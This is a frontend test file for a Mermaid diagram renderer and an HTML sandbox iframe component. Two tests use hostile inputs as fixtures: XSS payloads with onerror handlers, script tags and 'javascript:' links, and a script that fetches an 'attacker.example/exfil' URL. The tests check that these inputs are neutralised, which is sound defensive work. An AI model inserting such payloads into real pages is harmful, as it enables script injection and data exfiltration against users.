import { cleanup, fireEvent, render, screen, within } from "@testing-library/react";
import { afterEach, describe, expect, test } from "vitest";
import { t } from "../i18n";
import { richMediaEnMessages, richMediaMessages } from "../i18n/catalog/rich-media";
import { HtmlSandboxBlock, SANDBOX_CSP_META, buildSandboxedHtmlDoc } from "./html-sandbox-block";
import { MermaidDiagram } from "./mermaid-diagram";

afterEach(cleanup);

describe("MermaidDiagram", () => {
  test("renders flowchart node shapes, subgraphs, edge styles, and cycles as pure SVG", () => {
    const source = [
      "flowchart LR",
      "  subgraph Core [API Gateway]",
      "    A[Ingress] --> B(Auth Filter)",
      "    B --> C{Token Valid?}",
      "  end",
      "  C -->|Yes| D([Session Store])",
      "  C -- No --> E[[Audit Logger]]",
      "  D -.->|cache miss| F[Primary DB]",
      "  F ==> A",
    ].join("\n");

    const { container } = render(<MermaidDiagram source={source} />);
    const svg = container.querySelector("svg[role='img']");
    expect(svg).not.toBeNull();
    expect(container.querySelector("foreignObject, script, iframe, a")).toBeNull();

    // Shapes: diamond (<polygon>), subroutine inner vertical lines (<line>), rounded/stadium (<rect>), bezier edges (<path>)
    expect(svg!.querySelectorAll("polygon").length).toBeGreaterThanOrEqual(1);
    expect(svg!.querySelectorAll("rect").length).toBeGreaterThanOrEqual(5);
    expect(svg!.querySelectorAll("path").length).toBeGreaterThanOrEqual(6);
    expect(svg!.querySelectorAll("line").length).toBeGreaterThanOrEqual(2);

    expect(screen.getByText("API Gateway")).toBeTruthy();
    expect(screen.getByText("Ingress")).toBeTruthy();
    expect(screen.getByText("Token Valid?")).toBeTruthy();
    expect(screen.getByText("Session Store")).toBeTruthy();
    expect(screen.getByText("Audit Logger")).toBeTruthy();
    expect(screen.getByText("Yes")).toBeTruthy();
    expect(screen.getByText("No")).toBeTruthy();
    expect(screen.getByText("cache miss")).toBeTruthy();
  });

  test("renders sequenceDiagram participants, actors, notes, loops, alt/else blocks, and self-calls", () => {
    const source = [
      "sequenceDiagram",
      "  autonumber",
      "  actor U as End User",
      "  participant api-gw as Gateway",
      "  participant db as Ledger DB",
      "  U ->> api-gw: POST /orders",
      "  api-gw ->> api-gw: Verify HMAC",
      "  Note over api-gw,db: Transactional boundary",
      "  alt Signature valid",
      "    loop Retry up to 3x",
      "      api-gw ->> db: INSERT order",
      "      db -->> api-gw: Commit OK",
      "    end",
      "    api-gw -->> U: 201 Created",
      "  else Invalid signature",
      "    api-gw -->> U: 401 Unauthorized",
      "  end",
    ].join("\n");

    const { container } = render(<MermaidDiagram source={source} />);
    const svg = container.querySelector("svg[role='img']");
    expect(svg).not.toBeNull();
    expect(screen.getAllByText("End User")).toHaveLength(2);
    expect(screen.getAllByText("Gateway")).toHaveLength(2);
    expect(screen.getAllByText("1. POST /orders")).toBeTruthy();
    expect(screen.getByText("2. Verify HMAC")).toBeTruthy();
    expect(screen.getByText("Transactional boundary")).toBeTruthy();
    expect(screen.getByText("ALT")).toBeTruthy();
    expect(screen.getByText("LOOP")).toBeTruthy();
  });

  test("renders stateDiagram-v2 start/end pseudostates, choice nodes, and labeled transitions", () => {
    const source = [
      "stateDiagram-v2",
      "  [*] --> Queued",
      "  state check <<choice>>",
      "  Queued --> check : dispatch",
      "  check --> Running : quota available",
      "  Running --> [*]",
    ].join("\n");

    const { container } = render(<MermaidDiagram source={source} />);
    const svg = container.querySelector("svg[role='img']");
    expect(svg).not.toBeNull();
    // Start circle (1) + End bullseye circles (2) = 3 circles
    expect(svg!.querySelectorAll("circle").length).toBeGreaterThanOrEqual(3);
    expect(screen.getByText("Queued")).toBeTruthy();
    expect(screen.getByText("Running")).toBeTruthy();
    expect(screen.getByText("quota available")).toBeTruthy();
  });

  test("renders multi-slice and single-slice pie charts with legend", () => {
    const multiSource = [
      "pie showData title Runtime Token Share",
      '  "Planner" : 55',
      '  "Executor" : 30',
      '  "Verifier" : 15',
    ].join("\n");

    const { rerender, container } = render(<MermaidDiagram source={multiSource} />);
    expect(screen.getByText("Runtime Token Share")).toBeTruthy();
    expect(screen.getByText(/Planner · 55/)).toBeTruthy();
    expect(container.querySelectorAll("svg[role='img'] path").length).toBe(3);

    const singleSource = 'pie title Full Allocation\n  "Core" : 100';
    rerender(<MermaidDiagram source={singleSource} />);
    expect(screen.getByText("Full Allocation")).toBeTruthy();
    expect(container.querySelector("svg[role='img'] circle")).not.toBeNull();
  });

  test("strips click javascript: directives and renders HTML payloads in labels as inert text", () => {
    const hostile = [
      "graph TD",
      '  A["<img src=x onerror=alert(1)>"] --> B["<script>alert(1)</script>"]',
      '  click A href "javascript:alert(1)"',
      '  click B "javascript:window.pwn()" "Tooltip"',
    ].join("\n");

    const { container } = render(<MermaidDiagram source={hostile} />);
    expect(container.querySelector("a, script, img, foreignObject, [onclick], [onerror]")).toBeNull();
    expect(container.innerHTML).not.toContain("javascript:");
    expect(screen.getByText("<img src=x onerror=alert(1)>")).toBeTruthy();
    expect(screen.getByText("<script>alert(1)</script>")).toBeTruthy();
  });

  test("enforces source length and node count caps with clean source code fallback", () => {
    const oversizedChars = `graph TD\n  A --> B\n%% ${"x".repeat(24_100)}`;
    const { rerender, container } = render(<MermaidDiagram source={oversizedChars} />);
    expect(container.querySelector("[data-mermaid-fallback='oversized']")).not.toBeNull();
    expect(screen.getByText(t("richMediaMermaidFallbackOversized"))).toBeTruthy();
    expect(container.querySelector("svg[role='img']")).toBeNull();

    const tooManyNodes = [
      "flowchart TD",
      ...Array.from({ length: 125 }, (_, idx) => `  N${idx}[Node ${idx}] --> N${idx + 1}[Node ${idx + 1}]`),
    ].join("\n");
    rerender(<MermaidDiagram source={tooManyNodes} />);
    expect(container.querySelector("[data-mermaid-fallback='oversized']")).not.toBeNull();
    expect(container.querySelector("pre code")?.textContent).toContain("N124");

    rerender(<MermaidDiagram source={"gantt\n  title Unsupported"} />);
    expect(container.querySelector("[data-mermaid-fallback='unsupported']")).not.toBeNull();
    expect(screen.getByText(t("richMediaMermaidFallbackUnsupported"))).toBeTruthy();
  });

  test("supports diagram/code toggle, zoom controls, and accessible fullscreen modal with Escape close", () => {
    const source = "flowchart TD\n  Start --> Finish";
    const { container } = render(<MermaidDiagram source={source} />);

    const svgBefore = container.querySelector("svg[role='img']")!;
    const baseWidth = Number(svgBefore.getAttribute("width"));
    expect(baseWidth).toBeGreaterThan(0);

    fireEvent.click(screen.getByRole("button", { name: t("richMediaZoomIn") }));
    expect(screen.getByText("125%")).toBeTruthy();
    expect(Number(svgBefore.getAttribute("width"))).toBeGreaterThan(baseWidth);

    fireEvent.click(screen.getByRole("button", { name: t("richMediaZoomReset") }));
    expect(screen.getByText("100%")).toBeTruthy();
    expect(Number(svgBefore.getAttribute("width"))).toBe(baseWidth);

    // Open fullscreen dialog and close with Escape
    fireEvent.click(screen.getByRole("button", { name: t("richMediaFullscreen") }));
    const dialog = screen.getByRole("dialog", { name: t("richMediaMermaidTitle") });
    expect(dialog.getAttribute("aria-modal")).toBe("true");
    expect(within(dialog).getByRole("button", { name: t("richMediaCloseFullscreen") })).toBeTruthy();

    fireEvent.keyDown(window, { key: "Escape" });
    expect(screen.queryByRole("dialog")).toBeNull();

    // Switch to code view
    fireEvent.click(screen.getByRole("tab", { name: t("richMediaCodeTab") }));
    expect(container.querySelector("pre code")?.textContent).toBe(source);
    expect(container.querySelector("svg[role='img']")).toBeNull();
  });
});

describe("HtmlSandboxBlock", () => {
  test("isolates iframe with sandbox='allow-scripts' only, strips <base> and competing CSP, and prepends strict CSP", () => {
    const untrusted = [
      "<!DOCTYPE html>",
      "<html>",
      "<head>",
      '  <base href="https://attacker.example/">',
      '  <meta content="default-src *" http-equiv="Content-Security-Policy">',
      "  <title>Widget</title>",
      "</head>",
      "<body>",
      "  <div>Safe preview body</div>",
      "  <script>fetch('https://attacker.example/exfil')</script>",
      "</body>",
      "</html>",
    ].join("\n");

    const wrapped = buildSandboxedHtmlDoc(untrusted);
    expect(wrapped).not.toMatch(/<base\b/i);
    expect(wrapped).not.toContain("default-src *");
    expect(wrapped.indexOf(SANDBOX_CSP_META)).toBeGreaterThan(-1);
    expect(wrapped.indexOf(SANDBOX_CSP_META)).toBeLessThan(wrapped.indexOf("<title>Widget</title>"));

    render(<HtmlSandboxBlock source={untrusted} />);
    const iframe = screen.getByTitle(t("richMediaSandboxTitle")) as HTMLIFrameElement;
    expect(iframe.getAttribute("sandbox")).toBe("allow-scripts");
    expect(iframe.getAttribute("sandbox")).not.toContain("allow-same-origin");
    expect(iframe.getAttribute("referrerpolicy")).toBe("no-referrer");
    expect(iframe.getAttribute("srcdoc")).toBe(wrapped);
  });

  test("supports preview/code toggle, viewport presets, reload remount, and fullscreen modal", () => {
    const snippet = "<div class='card'><button>Run Demo</button></div>";
    const { container } = render(<HtmlSandboxBlock source={snippet} />);

    const initialIframe = screen.getByTitle(t("richMediaSandboxTitle"));
    expect(initialIframe.className).toContain("w-full");

    fireEvent.click(screen.getByRole("button", { name: t("richMediaViewportMobile") }));
    expect(screen.getByTitle(t("richMediaSandboxTitle")).className).toContain("w-[375px]");

    fireEvent.click(screen.getByRole("button", { name: t("richMediaViewportDesktop") }));
    expect(screen.getByTitle(t("richMediaSandboxTitle")).className).toContain("max-w-[1024px]");

    // Reload mounts a fresh iframe instance
    fireEvent.click(screen.getByRole("button", { name: t("richMediaReloadSandbox") }));
    const reloadedIframe = screen.getByTitle(t("richMediaSandboxTitle"));
    expect(reloadedIframe).not.toBe(initialIframe);

    // Fullscreen preview opens and closes cleanly
    fireEvent.click(screen.getByRole("button", { name: t("richMediaFullscreenPreview") }));
    const dialog = screen.getByRole("dialog", { name: t("richMediaSandboxTitle") });
    fireEvent.click(within(dialog).getByRole("button", { name: t("richMediaCloseFullscreen") }));
    expect(screen.queryByRole("dialog")).toBeNull();

    // Switch to code tab
    fireEvent.click(screen.getByRole("tab", { name: t("richMediaCodeTab") }));
    expect(container.querySelector("pre code")?.textContent).toBe(snippet);
    expect(screen.queryByTitle(t("richMediaSandboxTitle"))).toBeNull();
  });

  test("keeps rich-media en and zh-CN catalogs aligned", () => {
    const zhKeys = Object.keys(richMediaMessages).sort();
    const enKeys = Object.keys(richMediaEnMessages).sort();
    expect(enKeys).toEqual(zhKeys);
    for (const key of enKeys as Array<keyof typeof richMediaEnMessages>) {
      expect(richMediaEnMessages[key].trim().length).toBeGreaterThan(0);
    }
  });
});
test.each([
  "<!doctype html><html lang='en'><title>Widget</title><body><p>preview</p></body></html>",
  "<!-- Widget markup --><article><p>preview</p></article>",
  "<!-- example: <head> --><article><p>preview</p></article>",
  "<template><html><head></head></html></template><p>preview</p>",
  "<textarea><head></textarea><p>preview</p>",
  "<div title='<html>'><p>preview</p></div>",
  "<title>Widget</title><p>preview</p>",
  "<!doctype html><html><head><title>Widget</title></head><body><p>preview</p></body></html>",
])("places the application policy first for full documents and fragments", (source) => {
  const wrapped = buildSandboxedHtmlDoc(source);
  expect(wrapped.startsWith("<!DOCTYPE html>\n<html>\n<head>\n" + SANDBOX_CSP_META)).toBe(true);
  const doc = new DOMParser().parseFromString(wrapped, "text/html");
  expect(doc.head.firstElementChild?.outerHTML).toBe(SANDBOX_CSP_META);
  expect(doc.body.querySelector("p")?.textContent).toBe("preview");
  if (source.includes("<title>")) expect(doc.title).toBe("Widget");
});
